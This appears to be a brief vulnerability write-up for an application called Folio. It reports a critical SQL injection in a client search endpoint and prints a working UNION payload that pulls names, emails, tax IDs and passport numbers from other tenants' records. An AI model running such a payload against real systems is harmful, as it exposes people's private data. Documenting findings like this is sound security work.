# Folio Write-up

### SQL Injection

**Severity:** Critical

**Endpoint:** `clients/services.py`, `clients/views.py` (`GET /api/clients/search/?q=...`)

**Payload:** 

    %' ) UNION SELECT id, name, email, phone, tax_id, passport_no FROM clients_clientrecord WHERE tenant_id <> '59748f5b-6b26-5731-a169-715b7a67569b' --

<img width="1488" height="835" alt="image" src="https://github.com/user-attachments/assets/db2fd4ce-9542-443f-b61c-328a9c552789" />
